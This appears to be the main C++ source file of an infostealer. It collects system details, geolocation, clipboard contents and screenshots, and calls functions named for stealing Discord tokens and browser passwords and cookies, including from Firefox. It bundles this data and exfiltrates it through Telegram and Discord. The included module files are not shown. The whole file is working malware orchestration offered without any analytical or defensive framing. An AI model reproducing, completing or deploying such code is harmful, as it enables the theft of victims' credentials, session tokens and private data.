
#include <windows.h>
#include <gdiplus.h>
#include <iostream>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/geo.h"
#include "modules/clipboard.h"
#include "modules/screenshot.h"
#include "modules/report.h"
#include "modules/package.h"
#include "modules/dtoken.h"
#include "modules/browser.h"
#include "modules/gecko.h"
#include "modules/telegram.h"
#include "modules/discord.h"

#pragma comment(lib, "gdiplus.lib")

int main() {
    SetConsoleOutputCP(CP_UTF8);

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = CollectSysData();
    Geo geo = FetchGeo();
    std::string clip = GetClipboard();
    std::vector<Shot> shots = CaptureScreens();
    std::vector<DiscordHit> hits = StealDiscordTokens();
    BrowserOut brow = StealBrowsers();
    StealGecko(brow);

    std::string spark = BuildSpark(sys, geo);
    Package pkg = BuildPackage(sys, spark, clip, shots, hits, brow);

    std::cout << "[*] host=" << sys.host << " user=" << sys.user
              << " shots=" << shots.size() << " clip_len=" << clip.size()
              << " items=" << ClipItems(clip) << " ip=" << geo.query
              << " discord=" << hits.size()
              << " browsers=" << brow.nbrowsers << " pw=" << brow.npw << " ck=" << brow.nck << "\n";
    std::cout << spark << "\n" << BuildClip(clip) << "\n" << BuildTokenMsg(hits) << "\n"
              << brow.summary << "\n";


    ExfilTG(spark, clip, shots, sys.host, hits, brow, pkg);
    std::string pip = geo.query.empty() ? "n/a" : geo.query;
    ExfilDC(spark, clip, shots, sys.host, hits, pip, sys.host + " [@" + sys.user + "]", brow, pkg);

    std::cout << "[*] done\n";
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
